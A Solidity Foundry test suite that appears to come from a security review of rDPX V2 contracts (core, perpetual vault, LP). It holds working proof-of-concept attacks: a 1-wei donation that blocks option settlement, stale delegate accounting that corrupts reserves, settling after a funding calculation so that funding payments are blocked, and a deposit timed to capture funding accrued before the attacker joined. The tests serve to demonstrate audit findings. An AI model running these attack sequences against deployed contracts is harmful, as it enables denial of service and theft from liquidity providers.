// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.19;

import "forge-std/Test.sol";
import { ERC721Holder } from "@openzeppelin/contracts/token/ERC721/utils/ERC721Holder.sol";
import { PerpetualAtlanticVault } from "contracts/perp-vault/PerpetualAtlanticVault.sol";
import { PerpetualAtlanticVaultLP } from "contracts/perp-vault/PerpetualAtlanticVaultLP.sol";
import { MockToken } from "contracts/mocks/MockToken.sol";
import { MockRdpxEthPriceOracle } from "contracts/mocks/MockRdpxEthPriceOracle.sol";
import { MockDpxEthPriceOracle } from "contracts/mocks/MockDpxEthPriceOracle.sol";
import { MockVolatilityOracle } from "contracts/mocks/MockVolatilityOracle.sol";
import { MockOptionPricing } from "contracts/mocks/MockOptionPricing.sol";
import { MockRdpxV2ReceiptToken } from "contracts/mocks/MockRdpxV2ReceiptToken.sol";
import { RdpxReserve } from "contracts/reserve/RdpxReserve.sol";
import { RdpxV2Core } from "contracts/core/RdpxV2Core.sol";
import { RdpxV2Bond } from "contracts/core/RdpxV2Bond.sol";
import { DpxEthToken } from "contracts/dpxETH/DpxEthToken.sol";
import { RdpxDecayingBonds } from "contracts/decaying-bonds/RdpxDecayingBonds.sol";

// Fork-free setup (no curve or uniswap needed: reLP off, no peg functions).
contract ReviewASetup is Test, ERC721Holder {
  RdpxV2Core core;
  RdpxV2Bond bondNft;
  PerpetualAtlanticVault vault;
  PerpetualAtlanticVaultLP lp;
  RdpxDecayingBonds decaying;
  MockToken weth;
  MockToken rdpx;
  DpxEthToken dpxETH;
  MockVolatilityOracle vol;
  MockOptionPricing pricing;
  MockRdpxEthPriceOracle rdpxOracle;
  MockDpxEthPriceOracle dpxOracle;
  MockRdpxV2ReceiptToken receipt;
  RdpxReserve reserve;

  address attacker = address(0xA77A);
  address alice = address(0xA11CE);

  function setUp() public virtual {
    vm.warp(1_700_000_000);
    weth = new MockToken("Wrapped ETH", "WETH");
    rdpx = new MockToken("Rebate Token", "rDPX");
    dpxETH = new DpxEthToken();
    reserve = new RdpxReserve(address(rdpx));
    receipt = new MockRdpxV2ReceiptToken(address(weth), address(dpxETH));
    bondNft = new RdpxV2Bond();
    rdpx.mint(address(reserve), 100 ether);
    vol = new MockVolatilityOracle();
    pricing = new MockOptionPricing();
    rdpxOracle = new MockRdpxEthPriceOracle();
    dpxOracle = new MockDpxEthPriceOracle();
    vault = new PerpetualAtlanticVault("RDPX Vault", "PAV", address(weth), block.timestamp + 7 days);
    rdpxOracle.updateRdpxPrice(2e7);
    dpxOracle.updateDpxEthPrice(1e8);
    weth.mint(address(this), 100000 ether);
    rdpx.mint(address(this), 1000000 ether);
    vault.addToContractWhitelist(address(this));
    weth.approve(address(vault), type(uint256).max);

    core = new RdpxV2Core(address(weth));
    decaying = new RdpxDecayingBonds("RDPX Decaying Bonds", "RDPXDB");
    bondNft.grantRole(bondNft.MINTER_ROLE(), address(core));
    lp = new PerpetualAtlanticVaultLP(address(vault), address(core), address(weth), address(rdpx), "WETH");
    reserve.grantRole(reserve.RDPXV2CORE_ROLE(), address(core));
    vault.setAddresses(address(pricing), address(rdpxOracle), address(vol), address(1), address(rdpx), address(lp), address(core));
    core.setAddresses(address(0xC0), address(0xC1), address(decaying), address(vault), address(lp), address(reserve), address(receipt), address(100), address(0xC2), address(bondNft));
    core.setPricingOracleAddresses(address(rdpxOracle), address(dpxOracle));
    core.addToContractWhitelist(address(this));
    core.setBondDiscount(1e5);
    weth.approve(address(core), type(uint256).max);
    rdpx.approve(address(core), type(uint256).max);
    weth.approve(address(lp), type(uint256).max);
    lp.deposit(100 ether, address(this));
    vault.grantRole(vault.RDPXV2CORE_ROLE(), address(core));
    vault.addToContractWhitelist(address(core));
    dpxETH.grantRole(dpxETH.MINTER_ROLE(), address(core));
    dpxETH.grantRole(dpxETH.BURNER_ROLE(), address(core));
    decaying.grantRole(decaying.RDPXV2CORE_ROLE(), address(core));
    core.approveContractToSpend(address(rdpx), address(vault), type(uint256).max);
    core.approveContractToSpend(address(dpxETH), address(receipt), type(uint256).max);
    core.setBondMaturity(5 days);
    core.addAssetTotokenReserves(address(rdpx), "RDPX");
    core.addAssetTotokenReserves(address(weth), "WETH");
    core.addAssetTotokenReserves(address(dpxETH), "DPXETH");
    // seed core with some WETH reserves and sync
    weth.transfer(address(core), 50 ether);
    core.sync();
  }
}

contract ReviewATest is ReviewASetup {
  // A-01: one wei of collateral donated to the LP makes every settle revert.
  function test_A01_donationBlocksSettle() public {
    core.bond(1 ether, 0, address(this));
    uint256 optionId = 0;
    assertEq(vault.ownerOf(optionId), address(core));
    // price falls, option is ITM
    rdpxOracle.updateRdpxPrice(1e7);

    // control: settle works without the donation
    uint256 snap = vm.snapshot();
    uint256[] memory ids = new uint256[](1);
    ids[0] = optionId;
    core.settle(ids);
    vm.revertTo(snap);

    // attacker donates 1 wei of WETH to the LP
    weth.mint(attacker, 1);
    vm.prank(attacker);
    weth.transfer(address(lp), 1);

    vm.expectRevert(bytes("Not enough collateral was sent out"));
    core.settle(ids);
  }

  // A-02: delegate withdraw leaves totalWethDelegated inflated; sync then
  // understates the WETH reserve, and later reverts.
  function test_A02_withdrawLeavesTotalWethDelegated() public {
    (, uint256 wethBefore,) = core.getReserveTokenInfo("WETH");
    weth.mint(attacker, 40 ether);
    vm.startPrank(attacker);
    weth.approve(address(core), type(uint256).max);
    uint256 id = core.addToDelegate(40 ether, 10e8);
    core.withdraw(id);
    vm.stopPrank();
    assertEq(core.totalWethDelegated(), 40 ether, "stale total");
    assertEq(weth.balanceOf(attacker), 40 ether, "attacker got all back");
    core.sync();
    (, uint256 wethAfter,) = core.getReserveTokenInfo("WETH");
    assertEq(wethBefore - wethAfter, 40 ether, "reserve understated by 40");

    // again: the stale total exceeds the real balance and sync reverts
    vm.startPrank(attacker);
    id = core.addToDelegate(40 ether, 10e8);
    core.withdraw(id);
    vm.stopPrank();
    assertGt(core.totalWethDelegated(), weth.balanceOf(address(core)));
    vm.expectRevert(); // arithmetic underflow
    core.sync();
  }

  // A-02b: no attacker needed. An honest delegate whose WETH is partly used by
  // bondWithDelegate withdraws the rest; the unused part stays in totalWethDelegated,
  // so sync() removes it from the WETH reserve although it left the contract.
  function test_A02b_honestDelegateWithdrawUnderstatesReserve() public {
    weth.mint(alice, 10 ether);
    vm.startPrank(alice);
    weth.approve(address(core), type(uint256).max);
    uint256 id = core.addToDelegate(10 ether, 10e8);
    vm.stopPrank();

    uint256[] memory amounts = new uint256[](1);
    uint256[] memory ids = new uint256[](1);
    amounts[0] = 1 ether;
    ids[0] = id;
    core.bondWithDelegate(address(this), amounts, ids, 0);
    (, , , uint256 active) = core.getDelegatePosition(id);
    assertGt(active, 0);

    core.sync();
    (, uint256 wethSynced,) = core.getReserveTokenInfo("WETH");

    vm.prank(alice);
    uint256 out = core.withdraw(id);
    assertEq(out, 10 ether - active);

    core.sync();
    (, uint256 wethAfter,) = core.getReserveTokenInfo("WETH");
    // the core's own WETH did not change, but the reserve dropped by the withdrawn amount
    assertEq(wethSynced - wethAfter, out, "reserve understated by the withdrawn delegate WETH");
    assertEq(weth.balanceOf(address(core)) - core.totalWethDelegated(), wethAfter);
  }

  // A-04: settling an option after its funding was calculated for the epoch leaves
  // fundingPaymentsAccountedFor[pointer] > totalActiveOptions, so payFunding
  // (provideFunding) reverts with E6 for the rest of the epoch; the LP is not paid.
  function test_A04_settleAfterCalculateFundingBlocksPayFunding() public {
    core.bond(1 ether, 0, address(this));   // option 0, epoch 1
    core.bond(1 ether, 0, address(this));   // option 1, same strike
    (uint256 strike,,) = vault.optionPositions(0);
    vm.warp(vault.nextFundingPaymentTimestamp() + 1); // epoch 2
    uint256[] memory strikes = new uint256[](1);
    strikes[0] = strike;
    vault.calculateFunding(strikes);

    // control: provideFunding works here
    uint256 snap = vm.snapshot();
    core.provideFunding();
    vm.revertTo(snap);

    // normal admin flow: price drops, admin settles one ITM option
    rdpxOracle.updateRdpxPrice(1e7);
    uint256[] memory ids = new uint256[](1);
    ids[0] = 0;
    core.settle(ids);
    rdpxOracle.updateRdpxPrice(2e7);

    vm.expectRevert(abi.encodeWithSelector(PerpetualAtlanticVault.PerpetualAtlanticVaultError.selector, 6));
    core.provideFunding();
    // and the strike cannot be recalculated in the same epoch (E5)
    vm.expectRevert(abi.encodeWithSelector(PerpetualAtlanticVault.PerpetualAtlanticVaultError.selector, 5));
    vault.calculateFunding(strikes);
  }

  // A-03: deposit prices shares before updateFunding, so a depositor joining
  // right before a drip takes a share of funding accrued before he joined.
  function test_A03_depositBeforeUpdateFundingStealsAccrued() public {
    core.bond(10 ether, 0, address(this)); // buys options, premium sets the funding rate
    vm.warp(block.timestamp + 3 days);     // funding accrues but is not yet dripped

    uint256 dep = 100 ether;
    weth.mint(attacker, dep);
    vm.startPrank(attacker);
    weth.approve(address(lp), type(uint256).max);
    uint256 shares = lp.deposit(dep, attacker);
    (uint256 assetsOut, uint256 rdpxOut) = lp.redeem(shares, attacker, attacker);
    vm.stopPrank();
    emit log_named_uint("deposited", dep);
    emit log_named_uint("redeemed", assetsOut);
    assertEq(rdpxOut, 0);
    assertGt(assetsOut, dep, "attacker profits from funding accrued before deposit");
  }

  function test_A03_control_noProfitAfterSync() public {
    core.bond(10 ether, 0, address(this));
    vm.warp(block.timestamp + 3 days);
    vault.updateFunding();
    uint256 dep = 100 ether;
    weth.mint(attacker, dep);
    vm.startPrank(attacker);
    weth.approve(address(lp), type(uint256).max);
    uint256 shares = lp.deposit(dep, attacker);
    (uint256 assetsOut,) = lp.redeem(shares, attacker, attacker);
    vm.stopPrank();
    assertLe(assetsOut, dep);
  }
}
